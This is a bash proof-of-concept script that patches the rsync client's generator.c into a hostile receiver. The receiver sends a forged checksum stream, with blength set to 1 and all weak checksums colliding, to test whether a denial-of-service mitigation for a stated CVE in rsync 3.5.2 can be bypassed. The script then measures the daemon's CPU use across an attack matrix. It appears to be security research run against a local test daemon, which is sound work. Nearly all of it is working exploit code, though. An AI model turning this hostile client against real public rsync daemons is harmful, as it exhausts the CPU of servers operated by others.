#!/bin/bash
# ---------------------------------------------------------------------------
# Mitigation-bypass probe: probe a possible gap in rsync 3.5.2's CVE-2026-119741 mitigation.
#
# 3.5.2 added, in match.c hash_search():
#     if (++consecutive_false_offsets >= 4 && k > 1) { ... skip ... }
# where k = MIN(len, s->blength).  s->blength comes straight off the wire
# from an unauthenticated download peer via read_sum_head().  Setting
# blength = 1 makes k == 1, so the skip can NEVER fire.  The upstream
# regression test (hashsearch-collision-skip_test.py) only exercises
# --block-size=704, so this boundary is untested.
#
# Test model: a public READ-ONLY daemon is the sender; a hostile receiver
# supplies a checksum stream whose weak checksums all collide in one hash
# bucket (chain length = count) and whose strong checksums are all distinct
# and all wrong.  This is exactly the CVE-2026-119741 shape, the category
# upstream DOES assign CVEs to (repeating it across daemon connections
# exhausts host CPU), unlike a self-confined writable-receiver DoS.
#
# Only the CLIENT (hostile receiver) source is patched, to emit a fully
# controlled checksum stream. The daemon under test is STOCK ASan/UBSan 3.5.2.
# ---------------------------------------------------------------------------
set -u
R=WORK
W=$R/work
P=$R/poc/rsync_r04
GOOD=$W/rsync-asan/rsync
BAD=$W/rsync-r04-bad
PORT=8895
EV=$P/evidence.txt

rm -rf "$P" "$BAD"
mkdir -p "$P/pub" "$P/dest" "$P/logs" "$P/asan" "$P/cpu"
: > "$EV"
log(){ echo "$*" | tee -a "$EV"; }

log "=============================================================="
log "CVE-2026-119741 SKIP-BOUNDARY PROBE  $(date -Iseconds)"
log "$($GOOD --version 2>/dev/null | head -n 1)"
log "=============================================================="

# ------------------------------------------------------- [1] hostile client
log ""
log "=== [1] build hostile receiver (generator.c only) ==="
cp -a "$W/rsync-asan" "$BAD"
python3 - <<'PY'
p = "WORK/work/rsync-r04-bad/generator.c"
s = open(p).read()

old1 = "\tOFF_T offset = 0;\n\n\tsum_sizes_sqroot(&sum, len);"
new1 = "\tOFF_T offset = 0;\n\tint wb_attack = 0, wb_count = 0, wb_bl = 0;\n\n\tsum_sizes_sqroot(&sum, len);"
assert old1 in s, "ANCHOR1"
s = s.replace(old1, new1, 1)

old2 = "\tif (sum.count < 0)\n\t\treturn -1;\n\twrite_sum_head(f_out, &sum);"
new2 = """\tif (sum.count < 0)
\t\treturn -1;
\t{
\t\tconst char *wb = getenv("WB_ATTACK");
\t\tif (wb && *wb) {
\t\t\twb_attack = 1;
\t\t\twb_count = atoi(getenv("WB_COUNT"));
\t\t\twb_bl = atoi(getenv("WB_BLENGTH"));
\t\t\tsum.count = wb_count;
\t\t\tsum.blength = wb_bl;
\t\t\tsum.s2length = xfer_sum_len;
\t\t\tsum.remainder = 0;
\t\t\tsum.flength = (OFF_T)wb_count * wb_bl;
\t\t\tfprintf(stderr, "WB_ATTACK count=%d blength=%d s2length=%d\\n",
\t\t\t\twb_count, wb_bl, sum.s2length);
\t\t}
\t}
\twrite_sum_head(f_out, &sum);"""
assert old2 in s, "ANCHOR2"
s = s.replace(old2, new2, 1)

old3 = "\tfor (i = 0; i < sum.count; i++) {\n\t\tint32 n1 = (int32)MIN(len, (OFF_T)sum.blength);"
new3 = """\tfor (i = 0; i < sum.count; i++) {
\t\tif (wb_attack) {
\t\t\tchar fake[4096], sum2[MAX_DIGEST_LEN];
\t\t\tuint32 s1;
\t\t\tint bl = wb_bl < (int)sizeof fake ? wb_bl : (int)sizeof fake;
\t\t\t/* Constant-byte basis: every aligned window has the SAME weak
\t\t\t * checksum, so all records land in one hash bucket. */
\t\t\tmemset(fake, 'A', bl);
\t\t\ts1 = get_checksum1(fake, bl);
\t\t\t/* Distinct, deliberately wrong strong checksums defeat the
\t\t\t * last_false_sum2 short-circuit in hash_search(). */
\t\t\tmemset(sum2, 0, sizeof sum2);
\t\t\tsum2[0] = (char)(i & 0xff);
\t\t\tsum2[1] = (char)((i >> 8) & 0xff);
\t\t\tsum2[2] = 0x5a;
\t\t\twrite_int(f_out, s1);
\t\t\twrite_buf(f_out, sum2, sum.s2length);
\t\t\tcontinue;
\t\t}
\t\tint32 n1 = (int32)MIN(len, (OFF_T)sum.blength);"""
assert old3 in s, "ANCHOR3"
s = s.replace(old3, new3, 1)
open(p, "w").write(s)
print("PATCH_OK")
PY
[ $? -eq 0 ] || { log "PATCH_FAIL"; exit 1; }
( cd "$BAD" && make -j6 > "$P/logs/build.log" 2>&1 ) || {
    log "BUILD_FAIL"; tail -30 "$P/logs/build.log" | tee -a "$EV"; exit 1; }
grep -q "WB_ATTACK" "$BAD/generator.c" || { log "PATCH_NOT_APPLIED"; exit 1; }
log "BUILD_OK $BAD/rsync"

# --------------------------------------------------------------- [2] fixtures
log ""
log "=== [2] fixtures ==="
python3 - <<'PY'
import os
p = "WORK/poc/rsync_r04"
# Constant-byte daemon file: rolling weak checksum is identical at EVERY
# offset, which is what makes a single long hash chain reachable everywhere.
open(p + "/pub/data.bin", "wb").write(b"A" * 65536)
# Different basis on the receiver so --no-W forces the delta algorithm.
open(p + "/dest/data.bin", "wb").write(b"B" * 65536)
PY
cat > "$P/rsyncd.conf" <<EOF
pid file = $P/rsyncd.pid
port = $PORT
address = 127.0.0.1
use chroot = no
max connections = 8
log file = $P/logs/rsyncd.log
transfer logging = no
[pub]
  path = $P/pub
  read only = yes
  uid = root
  gid = root
EOF
log "daemon_file=65536B('A') receiver_basis=65536B('B') module=pub read_only=yes"

D_ASAN="detect_leaks=0:abort_on_error=1:symbolize=1:allocator_may_return_null=1:log_path=$P/asan/d_asan"
D_UBSAN="halt_on_error=0:print_stacktrace=1:log_path=$P/asan/d_ubsan"
C_ASAN="detect_leaks=0:abort_on_error=1:symbolize=1:allocator_may_return_null=1:log_path=$P/asan/c_asan"
C_UBSAN="halt_on_error=0:print_stacktrace=1:log_path=$P/asan/c_ubsan"
export ASAN_OPTIONS="$D_ASAN"
export UBSAN_OPTIONS="$D_UBSAN"

"$GOOD" --daemon --config="$P/rsyncd.conf" --no-detach > "$P/logs/daemon.log" 2>&1 &
DPID=$!
sleep 2
if ! kill -0 "$DPID" 2>/dev/null; then
    log "DAEMON_FAIL"; cat "$P/logs/daemon.log" | tee -a "$EV"; exit 1
fi
log "DAEMON_PID=$DPID"
cleanup(){ kill -9 "$DPID" 2>/dev/null; }
trap cleanup EXIT

# --------------------------------------------------------------- [3] matrix
# label:attack:count:blength
CASES="
baseline_noattack:0:0:0
atk_bl704_n1024:1:1024:704
atk_bl1_n256:1:256:1
atk_bl1_n1024:1:1024:1
atk_bl2_n1024:1:1024:2
atk_bl16_n1024:1:1024:16
"
log ""
log "=== [3] matrix (wall clock + sampled daemon CPU) ==="
printf '%-24s %-8s %-9s %-11s %-11s %s\n' LABEL RC WALL CPU_TOTAL CPU_MAX NOTE >> "$EV"
for line in $CASES; do
    IFS=: read -r label atk c bl <<< "$line"
    [ -z "$label" ] && continue
    cp "$P/dest/data.bin" "$P/dest/data.bin.bak" 2>/dev/null
    python3 -c "open('$P/dest/data.bin','wb').write(b'B'*65536)"

    python3 "$R/poc/rsync_r04_cpuwatch.py" --out "$P/cpu/$label.json" \
        > "$P/cpu/$label.txt" 2>&1 &
    WPID=$!
    t0=$(date +%s.%N)
    if [ "$atk" = "1" ]; then
        ENVSET="WB_ATTACK=1 WB_COUNT=$c WB_BLENGTH=$bl"
    else
        ENVSET="WB_ATTACK="
    fi
    timeout -k 3 90 env $ENVSET \
        ASAN_OPTIONS="$C_ASAN" UBSAN_OPTIONS="$C_UBSAN" \
        "$BAD/rsync" -a --no-W --port="$PORT" \
        rsync://127.0.0.1/pub/data.bin "$P/dest/data.bin" \
        > "$P/logs/$label.log" 2>&1
    rc=$?
    t1=$(date +%s.%N)
    kill -TERM "$WPID" 2>/dev/null
    wait "$WPID" 2>/dev/null
    el=$(awk -v a="$t0" -v b="$t1" 'BEGIN{printf "%.2f", b-a}')
    ct=$(python3 -c "import json;print(json.load(open('$P/cpu/$label.json'))['cpu_total_sec'])" 2>/dev/null || echo NA)
    cm=$(python3 -c "import json;print(json.load(open('$P/cpu/$label.json'))['cpu_max_pid_sec'])" 2>/dev/null || echo NA)
    note=$(grep -m1 "WB_ATTACK" "$P/logs/$label.log" 2>/dev/null | head -c 60)
    printf '%-24s rc=%-5s %-9s %-11s %-11s %s\n' \
        "$label" "$rc" "$el" "$ct" "$cm" "$note" | tee -a "$EV"
done

# --------------------------------------------------------------- [4] summary
log ""
log "=== [4] sanitizer + daemon log ==="
log "DAEMON_ASAN_LOGS=$(ls -1 "$P"/asan/d_asan.* 2>/dev/null | wc -l)"
log "DAEMON_UBSAN_LOGS=$(ls -1 "$P"/asan/d_ubsan.* 2>/dev/null | wc -l)"
log "CLIENT_ASAN_LOGS=$(ls -1 "$P"/asan/c_asan.* 2>/dev/null | wc -l) (harness artefacts)"
grep -E 'AddressSanitizer|runtime error:' "$P/logs/daemon.log" | head -10 | tee -a "$EV"
log "--- per-case CPU detail ---"
for f in "$P"/cpu/*.json; do
    [ -f "$f" ] || continue
    log "$(basename "$f"): $(tr -d '\n ' < "$f")"
done
log "DONE"
